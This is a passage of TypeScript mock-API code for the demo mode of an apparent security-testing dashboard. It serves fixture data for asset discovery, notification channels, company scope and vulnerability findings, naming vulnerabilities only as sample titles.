        ...(query.toLowerCase().includes("acme.com") ? { id: 504, company_id: companyID } : { company_id: companyID }),
        query,
        origin: "sync",
        status: "succeeded",
        total: items.length,
        returned_count: items.length,
      },
      items,
      count: items.length,
      stored: items.length,
      total: items.length,
      pages_fetched: 1,
      cached_pages: 1,
      api_queries: 1,
      truncated: false,
      import: null,
    };
  }
  if (path === "/asset-sources/fofa/import" && m === "POST") {
    const acme = Number(b.run_id) === 504;
    const run = acme
      ? { ...D.fofaRuns[0], id: 504, company_id: Number(b.company_id ?? 1), query: 'domain="acme.com"' }
      : (D.fofaRuns.find((candidate) => candidate.id === Number(b.run_id)) ?? D.fofaRuns[0]);
    const items = acme ? mockFofaQueryItems("acme.com") : D.fofaRunItems.filter((item) => item.run_id === run.id);
    const imported = items.filter((item) => item.imported);
    return {
      run,
      imported: imported.length,
      skipped: items.length - imported.length,
      asset_ids: imported.map((item) => item.id),
      targets: imported.map((item) => item.host),
    };
  }
  if (path === "/asset-sources/fofa/cache/expired" && m === "DELETE") return { deleted: 3 };
  if (seg[0] === "asset-sources" && seg[2] === "diffs") {
    return { diff: { added: 4, removed: 1, changed: 3, items: [] } };
  }

  // ── Workspace file manager (demo: static sample tree; writes/creates/deletes hit the {ok:true} write fallback below) ──
  // Notification fixtures keep the settings tabs and message-center screenshots representative.
  if (path === "/notify/meta")
    return {
      kinds: [
        { kind: "dingtalk", default_rate_per_min: 20, secret_keys: ["webhook", "secret"] },
        { kind: "feishu", default_rate_per_min: 20, secret_keys: ["webhook", "secret"] },
        { kind: "wecom", default_rate_per_min: 20, secret_keys: ["webhook"] },
        { kind: "webhook", default_rate_per_min: 30, secret_keys: ["webhook", "secret"] },
        { kind: "telegram", default_rate_per_min: 30, secret_keys: ["bot_token"] },
        { kind: "slack", default_rate_per_min: 20, secret_keys: ["webhook"] },
      ],
      enabled: true,
      public_base_url: "https://suncrow.example.com",
      digest_interval_min: "10",
      defaults: { digest_interval_min: 10 },
      stats: { channels: 3, channels_on: 3, pending: 2, failed: 1, sent_today: 47, backlog_age_ms: 126_000 },
    };
  if (path === "/notify/channels") {
    return {
      channels: [
        {
          id: 1,
          name: "#secops-alerts",
          kind: "slack",
          enabled: true,
          mode: "realtime",
          config: { webhook: "__masked__" },
          filter: { min_severity: "high", on_status_change: true, on_scan_job_finished: true },
          rate_per_min: 20,
          created_at: "2026-12-01T08:00:00Z",
          updated_at: "2026-12-09T05:10:00Z",
          secret_keys: ["webhook"],
        },
        {
          id: 2,
          name: "Feishu · security response",
          kind: "feishu",
          enabled: true,
          mode: "digest",
          config: { webhook: "__masked__", secret: "__masked__" },
          filter: { min_severity: "medium", on_page_change: true, on_asset_source_diff: true },
          rate_per_min: 20,
          created_at: "2026-12-02T09:00:00Z",
          updated_at: "2026-12-08T11:30:00Z",
          secret_keys: ["webhook", "secret"],
        },
        {
          id: 3,
          name: "Telegram · SOC bot",
          kind: "telegram",
          enabled: true,
          mode: "realtime",
          config: { chat_id: "-1002481630091", base_url: "https://api.telegram.org", bot_token: "__masked__" },
          filter: { min_severity: "critical", on_scan_node_offline: true, on_quota_alert: true },
          rate_per_min: 30,
          created_at: "2026-12-03T10:00:00Z",
          updated_at: "2026-12-09T04:50:00Z",
          secret_keys: ["bot_token"],
        },
      ],
    };
  }
  if (path === "/notify/deliveries")
    return {
      deliveries: [
        {
          id: 901,
          finding_id: "f-1",
          event_kind: "finding_created",
          channel_id: 1,
          channel_name: "#secops-alerts",
          channel_kind: "slack",
          state: "sent",
          attempts: 1,
          last_error: "",
          created_at: "2026-12-09T05:15:00Z",
          sent_at: "2026-12-09T05:15:02Z",
          next_attempt_at: "2026-12-09T05:15:00Z",
          title: "Error-based SQL injection in the site search API",
          severity: "high",
        },
        {
          id: 900,
          finding_id: "f-6",
          event_kind: "finding_created",
          channel_id: 3,
          channel_name: "Telegram · SOC bot",
          channel_kind: "telegram",
          state: "sent",
          attempts: 1,
          last_error: "",
          created_at: "2026-12-09T04:42:00Z",
          sent_at: "2026-12-09T04:42:01Z",
          next_attempt_at: "2026-12-09T04:42:00Z",
          title: "Full domain controller takeover via Jenkins credential theft",
          severity: "critical",
        },
        {
          id: 899,
          finding_id: "f-2",
          event_kind: "finding_status_changed",
          channel_id: 2,
          channel_name: "Feishu · security response",
          channel_kind: "feishu",
          state: "pending",
          attempts: 0,
          last_error: "",
          created_at: "2026-12-09T04:20:00Z",
          next_attempt_at: "2026-12-09T04:30:00Z",
          title: "IDOR in api.acme.com/v1/orders",
          severity: "high",
        },
        {
          id: 898,
          finding_id: "f-4",
          event_kind: "finding_status_changed",
          channel_id: 1,
          channel_name: "#secops-alerts",
          channel_kind: "slack",
          state: "failed",
          attempts: 3,
          last_error: "slack webhook returned 429 (rate limited)",
          created_at: "2026-12-09T03:55:00Z",
          next_attempt_at: "2026-12-09T04:05:00Z",
          title: "Reflected XSS on the Acme search page",
          severity: "medium",
        },
      ],
      total: 4,
      page: 1,
      page_size: 50,
    };
  if (path === "/workspace/list") return D.workspaceList(q.get("path") ?? "");
  if (path === "/workspace/read") return D.workspaceRead(q.get("path") ?? "");

  // ── stats ──
  if (path === "/stats") {
    return D.stats(task, { tasks: mockTasks, findings: mockFindings, activeTask: mockActiveTask });
  }

  // ── assets ──
  if (path === "/assets/counts") {
    return mockAssetCounts(q.get("task_id"), Number(q.get("company_id") ?? 0));
  }
  if (path === "/assets/overview") {
    const companyID = Number(q.get("company_id") ?? 0);
    const unassignedOnly = q.get("unassigned") === "1";
    const rows = mockAssets.filter((asset) => {
      if (asset.quality === "suspicious") return false;
      if (companyID > 0 && asset.company_id !== companyID) return false;
      if (unassignedOnly && asset.company_id != null) return false;
      return true;
    });
    const byType: Record<string, number> = {};
    const bySource: Record<string, number> = {};
    const companyCounts = new Map<number, number>();
    let assigned = 0;
    let unassigned = 0;
    let newLast7Days = 0;
    let staleLast30Days = 0;
    let serviceTotal = 0;
    let screenshotReady = 0;
    let httpFailed = 0;
    const now = Date.now();
    for (const asset of rows) {
      byType[asset.type] = (byType[asset.type] ?? 0) + 1;
      bySource[asset.source_kind] = (bySource[asset.source_kind] ?? 0) + 1;
      if (asset.type === "service") serviceTotal++;
      if (asset.type === "app" && (asset.status_code ?? 0) > 0 && (asset.status_code ?? 0) < 400) screenshotReady++;
      if ((asset.status_code ?? 0) >= 400) httpFailed++;
      if (asset.company_id == null) {
        unassigned++;
      } else {
        assigned++;
        companyCounts.set(asset.company_id, (companyCounts.get(asset.company_id) ?? 0) + 1);
      }
      const seen = Date.parse(asset.first_seen ?? asset.last_seen);
      if (Number.isFinite(seen)) {
        const age = now - seen;
        if (age <= 7 * 24 * 60 * 60 * 1000) newLast7Days++;
        if (age > 30 * 24 * 60 * 60 * 1000) staleLast30Days++;
      }
    }
    return {
      total: rows.length,
      assigned,
      unassigned,
      companies: companyCounts.size,
      new_last_7_days: newLast7Days,
      stale_last_30_days: staleLast30Days,
      service_total: serviceTotal,
      screenshot_ready: screenshotReady,
      screenshot_missing: Math.max(0, serviceTotal - screenshotReady),
      http_failed: httpFailed,
      dns_pending: rows.filter((asset) => asset.type === "root_domain" && !asset.record_value).length,
      by_type: byType,
      by_source: bySource,
      top_companies: [...companyCounts.entries()]
        .map(([id, count]) => ({
          company_id: id,
          name: mockCompanies.find((company) => company.id === id)?.name ?? `Company ${id}`,
          count,
        }))
        .sort((a, b) => b.count - a.count || a.name.localeCompare(b.name))
        .slice(0, 8),
    } satisfies AssetOverview;
  }
  if (path === "/assets/health") {
    const companyID = Number(q.get("company_id") ?? 0);
    const unassignedOnly = q.get("unassigned") === "1";
    const rows = mockAssets.filter((asset) => {
      if (companyID > 0 && asset.company_id !== companyID) return false;
      if (unassignedOnly && asset.company_id != null) return false;
      return asset.quality !== "suspicious";
    });
    const httpRows = rows.filter((asset) => asset.type === "app" || asset.type === "service");
    const apps = rows.filter((asset) => asset.type === "app");
    const appStatus = (predicate: (asset: Asset) => boolean) => apps.filter(predicate).length;
    const httpDetailRows = rows.filter(
      (asset) =>
        (asset.type === "app" || asset.type === "service" || asset.type === "endpoint") &&
        /^https?:\/\//i.test(asset.url ?? ""),
    );
    const dnsRows = rows.filter(
      (asset) => Boolean(asset.domain || asset.root_domain) || /^https?:\/\//i.test(asset.url ?? ""),
    );
    const serviceRows = rows.filter(
      (asset) => asset.type === "ip" || asset.type === "service" || asset.type === "endpoint",
    );
    const identityRows = rows.filter(
      (asset) => asset.type === "ip" || asset.type === "root_domain" || asset.type === "subdomain",
    );
    const relationshipRows = rows.filter((asset) => Boolean(asset.domain || asset.url));
    return {
      http_total: httpRows.length,
      status_covered: appStatus((asset) => asset.status_code != null),
      title_covered: appStatus((asset) => Boolean(asset.page_title)),
      favicon_covered: appStatus((asset) => Boolean(asset.favicon_url || asset.favicon_mmh3)),
      screenshot_covered: appStatus((asset) => (asset.status_code ?? 0) > 0 && (asset.status_code ?? 0) < 400),
      screenshot_pending: Math.max(0, apps.length - appStatus((asset) => Boolean(asset.page_title))),
      screenshot_skipped: 1,
      probe_pending: 2,
      probe_backoff: 1,
      invalid_screenshot_refs: 0,
      stale_screenshot_jobs: 0,
      screenshot_artifacts: appStatus((asset) => Boolean(asset.page_title)),
      screenshot_zero_bytes: 0,
      screenshot_bytes: appStatus((asset) => Boolean(asset.page_title)) * 184_320,
      structured_total: rows.length,
      structured_covered: rows.filter(
        (asset) => asset.status_code != null || Boolean(asset.domain || asset.ip || asset.page_title),
      ).length,
      http_detail_total: httpDetailRows.length,
      http_detail_covered: httpDetailRows.filter((asset) => asset.status_code != null || Boolean(asset.page_title))
        .length,
      dns_total: dnsRows.length,
      dns_covered: dnsRows.filter((asset) => Boolean(asset.ip || asset.record_type || asset.record_value)).length,
      certificate_total: httpDetailRows.length,
      certificate_covered: Math.round(httpDetailRows.length * 0.6),
      service_total: serviceRows.length,
      service_covered: serviceRows.filter((asset) => asset.type === "service" || (asset.open_ports?.length ?? 0) > 0)
        .length,
      identity_total: identityRows.length,
      identity_covered: identityRows.filter((asset) => Boolean(asset.ip || asset.domain)).length,
      relationship_total: relationshipRows.length,
      relationship_covered: Math.round(relationshipRows.length * 0.55),
    } satisfies AssetHealth;
  }
  if (path === "/assets/families" && m === "GET") {
    const companyID = Number(q.get("company_id") ?? 0);
    const unassignedOnly = q.get("unassigned") === "1";
    const query = (q.get("q") ?? "").trim().toLowerCase();
    const limit = Math.min(200, Math.max(1, Number(q.get("limit") ?? 25)));
    const offset = Math.max(0, Number(q.get("offset") ?? 0));
    const families = [...mockAssetFamilyGroups(companyID, unassignedOnly).entries()]
      .filter(([root]) => !query || root.includes(query))
      .map(([root, assets]) => mockAssetFamilySummary(root, assets))
      .sort((a, b) => b.total - a.total || a.root_domain.localeCompare(b.root_domain));
    return {
      count: families.slice(offset, offset + limit).length,
      total: families.length,
      families: families.slice(offset, offset + limit),
    };
  }
  if (path === "/assets/family" && m === "GET") {
    const root = (q.get("root_domain") ?? "").trim().toLowerCase();
    if (!root) throw new Error("root_domain is required");
    const companyID = Number(q.get("company_id") ?? 0);
    const unassignedOnly = q.get("unassigned") === "1";
    const assets = mockAssetFamilyGroups(companyID, unassignedOnly).get(root) ?? [];
    if (assets.length === 0) throw new Error("asset family not found");
    const summary = mockAssetFamilySummary(root, assets);
    const sources = new Map<
      string,
      { source_kind: Asset["source_kind"]; asset_count: number; observation_count: number }
    >();
    for (const asset of assets) {
      const source = sources.get(asset.source_kind) ?? {
        source_kind: asset.source_kind,
        asset_count: 0,
        observation_count: 0,
      };
      source.asset_count++;
      source.observation_count += asset.source_count ?? 1;
      sources.set(asset.source_kind, source);
    }
    const perType = Math.min(100, Math.max(1, Number(q.get("per_type") ?? 20)));
    const picked: Asset[] = [];
    const seen = new Set<number>();
    for (const type of ["root_domain", "subdomain", "service", "endpoint", "app", "ip"] as const) {
      for (const asset of assets.filter((candidate) => candidate.type === type).slice(0, perType)) {
        if (seen.has(asset.id)) continue;
        seen.add(asset.id);
        picked.push(asset);
      }
    }
    return {
      family: {
        root_domain: root,
        counts: {
          root_domain: summary.root_domain_count,
          subdomain: summary.subdomain_count,
          service: summary.service_count,
          endpoint: summary.endpoint_count,
          app: assets.filter((asset) => asset.type === "app").length,
          ip: summary.ip_count,
        },
        ip_count: summary.ip_count,
        total: summary.total,
        last_seen: summary.last_seen,
        sources: [...sources.values()],
        assets: picked,
      } satisfies AssetFamilyDetail,
    };
  }
  if (path === "/assets/quality") {
    const companyID = Number(q.get("company_id") ?? 0);
    const reasons: Record<string, number> = {};
    let suspicious = 0;
    for (const asset of mockAssets) {
      if (companyID > 0 && asset.company_id !== companyID) continue;
      if (asset.quality !== "suspicious") continue;
      suspicious++;
      const reason = asset.quality_reason ?? "unspecified";
      reasons[reason] = (reasons[reason] ?? 0) + 1;
    }
    return { suspicious, reasons };
  }
  if (path === "/assets/facets") {
    const companyID = Number(q.get("company_id") ?? 0);
    const limit = Number(q.get("limit") ?? 12);
    return mockAssetFacets(q.get("type") ?? "", companyID, limit);
  }
  if (seg[0] === "assets" && seg.length === 3 && seg[2] === "provenance" && m === "GET") {
    const asset = mockAssets.find((item) => item.id === Number(seg[1]));
    return { asset_id: Number(seg[1]), provenance: asset ? mockAssetProvenance(asset) : [] };
  }
  if (seg[0] === "assets" && seg.length === 3 && seg[2] === "completion" && m === "GET") {
    const asset = mockAssets.find((item) => item.id === Number(seg[1]));
    if (!asset) throw new Error("asset not found");
    return { completion: mockAssetCompletion(asset) };
  }
  if (path === "/assets/enrich" && m === "POST") {
    const ids = Array.isArray(b.ids) ? b.ids.map(Number) : [];
    return { queued: ids.flatMap((id) => [`dns:${id}`, `http:${id}`]), skipped: [], dropped: [] };
  }
  if (path === "/assets" && m === "GET") {
    const type = q.get("type") ?? "";
    const taskID = q.get("task_id");
    const numericTaskID = taskID ? mockTaskAssetID(taskID) : undefined;
    const dsl = q.get("dsl") ?? "";
    const companyID = Number(q.get("company_id") ?? 0);
    const list = mockAssets.filter((asset) => {
      if (type && asset.type !== type) return false;
      if (taskID && (numericTaskID === undefined || !asset.task_ids.includes(numericTaskID))) return false;
      if (companyID > 0 && asset.company_id !== companyID) return false;
      return !dsl || mockAssetMatchesDSL(asset, dsl);
    });
    const limit = Number(q.get("limit") ?? 50);
    const offset = Number(q.get("offset") ?? 0);
    const page = list.slice(offset, offset + limit).map((asset) => (taskID ? mockAssetForTask(taskID, asset) : asset));
    return { count: page.length, total: list.length, assets: page };
  }
  if (path === "/assets" && m === "DELETE") {
    const ids = new Set(Array.isArray(b.ids) ? b.ids.map(Number) : []);
    let deleted = 0;
    for (let index = mockAssets.length - 1; index >= 0; index--) {
      if (!ids.has(mockAssets[index].id)) continue;
      mockAssets.splice(index, 1);
      deleted++;
    }
    return { deleted };
  }
  if (seg[0] === "tasks" && seg[2] === "assets" && seg.length === 3 && m === "POST") {
    const task = mockTasks.find((item) => item.id === seg[1]);
    const numericTaskID = mockTaskAssetID(seg[1]);
    if (!task || numericTaskID === undefined) throw new Error("task not found");
    if (Array.isArray(b.scope)) {
      if (b.scope.length === 0) throw new Error("fill in a valid test scope");
      const rules: CompanyScopeRule[] = b.scope.map((candidate, index) => {
        if (typeof candidate === "string") {
          const issue = classifyCompanyScopeLine(candidate, index + 1);
          if (!issue.rule || issue.error)
            throw new Error(`Scope entry ${index + 1} is invalid: ${issue.error ?? "unrecognized"}`);
          return issue.rule;
        }
        const item = candidate as { kind?: unknown; value?: unknown };
        const value = String(item?.value ?? "").trim();
        const rule =
          item?.kind && isCompanyScopeKind(item.kind)
            ? { kind: item.kind, value }
            : classifyCompanyScopeLine(value, index + 1).rule;
        const error = rule ? companyScopeRuleError(rule) : "unrecognized";
        if (!rule || error) throw new Error(`Scope entry ${index + 1} is invalid: ${error}`);
        return rule;
      });
      const mutation: TaskAssetScopeMutation = {
        requested: rules.length,
        assets_linked: 0,
        assets_existing: 0,
        scopes_added: 0,
        scopes_existing: 0,
      };
      const currentScopes = mockTaskScopes.get(seg[1]) ?? [];
      const scopeKeys = new Set(
        currentScopes.map((row) => `${row.kind}|${row.domain ?? row.net ?? row.value ?? row.company_id ?? ""}`),
      );
      for (const rule of rules) {
        const normalized = normalizeCompanyScopeValue(rule);
        const scope: TaskScopeRow = {
          id: Date.now() + currentScopes.length,
          task_id: numericTaskID,
          kind: rule.kind === "domain" ? "root_domain" : rule.kind,
          source: "manual",
          reason: "manually added by the user on the test assets page",
          approved_by_operator: true,
        };
        if (rule.kind === "domain") scope.domain = normalized;
        else if (rule.kind === "ip") scope.net = `${normalized}/${normalized.includes(":") ? 128 : 32}`;
        else if (rule.kind === "cidr") scope.net = normalized;
        else scope.value = normalized;
        const scopeKey = `${scope.kind}|${scope.domain ?? scope.net ?? scope.value ?? ""}`;
        if (scopeKeys.has(scopeKey)) mutation.scopes_existing++;
        else {
          scopeKeys.add(scopeKey);
          currentScopes.push(scope);
          mutation.scopes_added++;
        }

        if (rule.kind !== "domain" && rule.kind !== "ip") continue;
        const type = rule.kind === "domain" ? "root_domain" : "ip";
        let asset = mockAssets.find((item) =>
          type === "root_domain"
            ? item.type === type && item.domain === normalized
            : item.type === type && item.ip === normalized,
        );
        const alreadyLinked = asset?.task_ids.includes(numericTaskID) ?? false;
        if (!asset) {
          const nextID = mockAssets.reduce((max, item) => Math.max(max, item.id), 0) + 1;
          asset = {
            id: nextID,
            type,
            task_ids: [],
            ...(type === "root_domain" ? { domain: normalized, root_domain: normalized } : { ip: normalized }),
            last_seen: new Date().toISOString(),
            source_kind: "manual",
            source_ref: "task-assets",
            source_count: 1,
          };
          mockAssets.push(asset);
        }
        if (alreadyLinked) mutation.assets_existing++;
        else {
          asset.task_ids.push(numericTaskID);
          mutation.assets_linked++;
        }
        setMockTaskAssetSource(seg[1], asset.id, {
          task_source: "manual",
          task_source_summary: "manually added by the user on the test assets page",
          task_source_node_id: undefined,
        });
      }
      mockTaskScopes.set(seg[1], currentScopes);
      return mutation;
    }
    const ids = [...new Set(Array.isArray(b.asset_ids) ? b.asset_ids.map(Number) : [])];
    const sourceSummary = String(b.source_summary ?? "").trim();
    if (ids.length === 0 || ids.length > 100 || !sourceSummary)
      throw new Error("select assets and fill in the source note");
    const requestedAssets = ids.map((id) => mockAssets.find((asset) => asset.id === id));
    if (requestedAssets.some((asset) => !asset)) throw new Error("asset not found");
    const mutation: TaskAssetMutation = { requested: ids.length, attached: 0, existing: 0 };
    for (const asset of requestedAssets) {
      if (!asset) continue;
      if (asset.task_ids.includes(numericTaskID)) mutation.existing++;
      else {
        asset.task_ids.push(numericTaskID);
        mutation.attached++;
      }
      setMockTaskAssetSource(seg[1], asset.id, {
        task_source: "manual",
        task_source_summary: sourceSummary,
        task_source_node_id: undefined,
      });
    }
    return mutation;
  }
  if (seg[0] === "tasks" && seg[2] === "assets" && seg.length === 4 && m === "DELETE") {
    const numericTaskID = mockTaskAssetID(seg[1]);
    const asset = mockAssets.find((item) => item.id === Number(seg[3]));
    if (numericTaskID === undefined || !asset) throw new Error("task or asset not found");
    if (!asset.task_ids.includes(numericTaskID)) throw new Error("asset is not linked to the current task");
    asset.task_ids = asset.task_ids.filter((id) => id !== numericTaskID);
    deleteMockTaskAssetSources(seg[1], asset.id);
    return { detached: asset.id };
  }
  if (seg[0] === "tasks" && seg[2] === "intent-assets" && seg.length === 3 && m === "GET") {
    let mappings: Array<{ intentID: string; assetID: number; summary: string }> = [];
    if (seg[1] === "t-acme-web") {
      mappings = [
        {
          intentID: "i3",
          assetID: 6,
          summary: "The admin feature enumeration intent was selected from the preceding subdomain finding",
        },
        { intentID: "i5", assetID: 3, summary: "The order API testing intent was selected from the API task goal" },
      ];
    } else if (seg[1] === "t-acme-api") {
      mappings = [
        { intentID: "i5", assetID: 3, summary: "The order API testing intent was selected from the API task goal" },
      ];
    }
    const sourceTaskID = mockTaskAssetID(seg[1]) ?? 0;
    const assets: IntentAsset[] = mappings.flatMap((mapping) => {
      const storedAsset = mockAssets.find((item) => item.id === mapping.assetID);
      if (!storedAsset) return [];
      const asset = mockAssetForTask(seg[1], storedAsset);
      return [
        {
          intent_id: mapping.intentID,
          asset_id: asset.id,
          type: asset.type,
          label: asset.domain ?? asset.ip ?? asset.app_name ?? asset.url ?? asset.service_name ?? `#${asset.id}`,
          source: asset.task_source ?? "agent",
          source_summary: asset.task_source_summary ?? mapping.summary,
          source_node_id: asset.task_source_node_id,
          source_task_id: sourceTaskID,
          inherited: false,
        },
      ];
    });
    return { assets };
  }

  // ── companies ──
  if (path === "/companies" && m === "GET") {
    return mockCompanies.map((company) => ({
      ...structuredClone(company),
      logo_url: company.logo || company.logo_url,
      asset_count: mockAssets.filter((asset) => asset.company_id === company.id).length,
    }));
  }
  if (path === "/companies" && m === "POST") {
    const name = String(b.name ?? "").trim();
    if (!name) throw new Error("company name cannot be empty");
    if (mockCompanies.some((company) => company.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("company already exists");
    }
    const id = mockCompanies.reduce((max, company) => Math.max(max, company.id), 0) + 1;
    const scopeResult = mockScopeRows(id, b.scope);
    const company: Company = { id, name, asset_count: 0, scope: scopeResult.rows };
    mockCompanies.push(company);
    return {
      id,
      created: true,
      scope_added: scopeResult.rows.length,
      scope_skipped: scopeResult.skipped,
      scope_invalid: scopeResult.invalid,
    };
  }
  if (seg[0] === "companies" && seg[2] === "scope" && m === "POST") {
    const company = mockCompanies.find((item) => item.id === Number(seg[1]));
    if (!company) throw new Error("company not found");
    const reset = b.reset === true;
    const scopeResult = mockScopeRows(company.id, b.scope, reset ? [] : (company.scope ?? []));
    if (reset && scopeResult.invalid > 0)
      throw new Error("company scope contains invalid rules; the original scope was not overwritten");
    company.scope = reset ? scopeResult.rows : [...(company.scope ?? []), ...scopeResult.rows];
    return { added: scopeResult.rows.length, skipped: scopeResult.skipped, invalid: scopeResult.invalid };
  }
  if (seg[0] === "companies" && seg[2] === "logo" && m === "PUT") {
    const company = mockCompanies.find((item) => item.id === Number(seg[1]));
    if (!company) throw new Error("company not found");
    if (b.reset === true) {
      company.logo = "";
      company.logo_url = undefined;
      company.logo_source = "default";
      return { logo_source: "default" };
    }
    const url = String(b.url ?? "").trim();
    if (!url) throw new Error("logo URL is required");
    company.logo = url;
    company.logo_url = url;
    company.logo_source = "custom";
    return { logo_source: "custom" };
  }
  if (seg[0] === "companies" && seg.length === 2 && m === "DELETE") {
    const id = Number(seg[1]);
    const index = mockCompanies.findIndex((item) => item.id === id);
    if (index < 0) throw new Error("company not found");
    mockCompanies.splice(index, 1);
    let assetsDeleted = 0;
    for (let assetIndex = mockAssets.length - 1; assetIndex >= 0; assetIndex--) {
      const asset: Asset = mockAssets[assetIndex];
      if (asset.company_id !== id) continue;
      if (b.delete_assets === true) {
        mockAssets.splice(assetIndex, 1);
        assetsDeleted++;
      } else {
        delete asset.company_id;
      }
    }
    return { deleted: 1, assets_deleted: assetsDeleted };
  }

  // ── exploration ──
  if (path === "/exploration/frontier") return D.frontier;
  if (path === "/exploration/findings/stats") {
    const vulnclasses = Array.from(new Set(mockFindings.map((f) => f.vulnclass))).sort();
    // "By task" dropdown: tasks with findings + description + count (mock task ids are strings, used directly as ids).
    const taskMap = new Map<string, { name: string; description: string; count: number }>();
    for (const f of mockFindings) {
      if (!f.task_id) continue;
      const owner = mockTasks.find((candidate) => candidate.id === f.task_id);
      const cur = taskMap.get(f.task_id) ?? {
        name: owner?.name ?? "",
        description: f.task_description ?? "",
        count: 0,
      };
      cur.count++;
      taskMap.set(f.task_id, cur);
    }
    const tasks = Array.from(taskMap, ([id, v]) => ({ id, name: v.name, description: v.description, count: v.count }));
    return {
      total: mockFindings.length,
      pending: mockFindings.filter((f) => f.status === "pending").length,
      submitted: mockFindings.filter((f) => (f.report_state ?? "none") === "submitted").length,
      accepted: mockFindings.filter((f) => f.report_state === "accepted").length,
      critical: mockFindings.filter((f) => f.severity === "critical").length,
      high: mockFindings.filter((f) => f.severity === "high").length,
      medium: mockFindings.filter((f) => f.severity === "medium").length,
      low: mockFindings.filter((f) => f.severity === "low").length,
      vulnclasses,
      tasks,
    };
  }
  if (path === "/exploration/findings/bulk-report-state" && m === "POST") {
    const ids = Array.isArray(b.ids) ? b.ids : [];
    const state = typeof b.report_state === "string" ? b.report_state : "";
    let updated = 0;
    let missing = 0;
    const results = ids.map((id) => {
      const key = String(id);
      const f = mockFindings.find((item) => item.id === key);
      if (!f) {
        missing++;
        return { id, found: false, changed: false };
      }
      const from = f.report_state ?? "none";
      const changed = from !== state;
      if (changed) {
        f.report_state = state as typeof f.report_state;
        updated++;
      }
      return { id, found: true, changed, from };
    });
    return { updated, missing, results };
  }
  if (path === "/exploration/findings/asset-tree") {
    const list = mockApplyAssetScope(mockFilterFindings(q), null);
    return { nodes: mockBuildAssetTree(list), finding_total: list.length, truncated: false };
  }
  if (path === "/exploration/findings/groups") {
    const severityOrder = { critical: 4, high: 3, medium: 2, low: 1 } as const;
    const list = mockApplyAssetScope(mockFilterFindings(q), q.get("asset_scope"));

    const grouped = new Map<string, typeof list>();
    for (const finding of list) {
      const key = finding.task_id ?? "__unassigned__";
      grouped.set(key, [...(grouped.get(key) ?? []), finding]);
    }
    const groups = Array.from(grouped, ([key, items]) => {
      const owner = mockTasks.find((candidate) => candidate.id === key);
      return {
        task_id: key === "__unassigned__" ? null : key,
        task_name: owner?.name ?? "",
        task_description: owner?.description ?? items[0]?.task_description ?? "",
        task_status: owner?.status ?? "",
        count: items.length,
        critical: items.filter((finding) => finding.severity === "critical").length,
        high: items.filter((finding) => finding.severity === "high").length,
        medium: items.filter((finding) => finding.severity === "medium").length,
        low: items.filter((finding) => finding.severity === "low").length,
        last_found_at: items.reduce((latest, finding) => (finding.ts > latest ? finding.ts : latest), ""),
        max_severity: Math.max(...items.map((finding) => severityOrder[finding.severity])),
      };
    });
    groups.sort((left, right) =>
      q.get("sort") === "severity"
        ? right.max_severity - left.max_severity || right.last_found_at.localeCompare(left.last_found_at)
        : right.last_found_at.localeCompare(left.last_found_at),
    );
    const rawPage = Number(q.get("page") ?? 1);
    const rawPageSize = Number(q.get("limit") ?? 10);
    const page = Number.isFinite(rawPage) && rawPage > 0 ? Math.floor(rawPage) : 1;
    const pageSize = Number.isFinite(rawPageSize) && rawPageSize > 0 ? Math.min(100, Math.floor(rawPageSize)) : 10;
    return {
      items: groups.slice((page - 1) * pageSize, page * pageSize),
      total: groups.length,
      finding_total: list.length,
      page,
      page_size: pageSize,
    };
  }
  if (path === "/exploration/findings/retests/active" && m === "GET") {
    return {
      retests: mockRetests
        .filter((item) => ["pending", "running"].includes(item.status) && item.conversation_id != null)
        .map((item) => ({
          id: item.id,
          finding_id: D.findings[item.finding_id - 1].id,
          conversation_id: item.conversation_id,
          status: item.status,
        })),
    };
  }
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "retests") {
    const finding = mockFindings.find((item) => item.id === seg[2]);
    if (!finding) throw new Error("finding not found");
    const findingID = D.findings.findIndex((item) => item.id === finding.id) + 1;
    if (m === "GET") return { retests: structuredClone(mockRetests.filter((item) => item.finding_id === findingID)) };
    if (m === "POST") {
      const existing = mockRetests.find(
        (item) => item.finding_id === findingID && ["pending", "running"].includes(item.status),
      );
      if (existing) return { retest: structuredClone(existing), created: false };
      const now = new Date().toISOString();
      const conversationID = mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1;
      mockConversations.unshift({
        id: conversationID,
        agent_key: "retester",
        title: `Retest #${finding.id} · ${finding.name || finding.vulnclass}`,
        pinned: false,
        created_at: now,
        updated_at: now,
      });
      const retest: FindingRetest = {
        id: mockRetests.length + 1,
        finding_id: findingID,
        conversation_id: conversationID,
        status: "running",
        verdict: "",
        notes: String(b.notes ?? ""),
        summary: "",
        evidence: "",
        error: "",
        created_at: now,
        started_at: now,
        finished_at: null,
      };
      mockRetests.unshift(retest);
      mockRetestMessages[conversationID] = [
        {
          seq: 1,
          worker: "retester",
          ts: now,
          kind: "user",
          summary: `Please retest finding #${finding.id}`,
          detail: retest.notes,
        },
        {
          seq: 2,
          worker: "retester",
          ts: now,
          kind: "text",
          summary: "Demo retest in progress (no requests sent to the target)",
          detail: "Demo retest in progress (no requests sent to the target)",
        },
      ];
      return { retest: structuredClone(retest), created: true };
    }
  }
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "deepen" && m === "POST") {
    const finding = mockFindings.find((candidate) => candidate.id === seg[2]);
    const description = String(b.description ?? "").trim();
    if (!description) throw new Error("description is required");
    if ([...description].length > 4000) throw new Error("description must be at most 4000 characters");
    if (!finding) throw new Error("finding not found");
    if (!finding.task_id || !mockTasks.some((candidate) => candidate.id === finding.task_id)) {
      throw new Error("finding origin task or node is no longer available");
    }
    return {
      task_id: finding.task_id,
      intent_id: `mock-deepen-${Date.now()}`,
      state: "open",
      queued: false,
    };
  }
  // Related traffic evidence: list / bind / edit / unbind / reorder / single message detail (in-memory in the demo).
  // seg = ["exploration","findings",<id>,"traffic", ...]
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "traffic") {
    const findingID = seg[2];
    if (!mockFindings.some((item) => item.id === findingID)) throw new Error("finding not found");
    const bindings = mockTrafficBindings(findingID);
    const bumpVersion = () => {
      mockFindingTrafficVersion[findingID] = (mockFindingTrafficVersion[findingID] ?? 1) + 1;
    };

    // Single message detail: GET /traffic/{binding_id}
    if (seg.length === 5 && seg[4] !== "order" && m === "GET") {
      const binding = bindings.find((item) => item.id === seg[4]);
      if (!binding) throw new Error("evidence not found");
      const body = mockEvidenceBodies[binding.snapshot.source_traffic_id] ?? { req: "", resp: "" };
      return {
        binding: structuredClone(binding),
        request: mockEvidencePreview(body.req),
        response: mockEvidencePreview(body.resp),
      };
    }
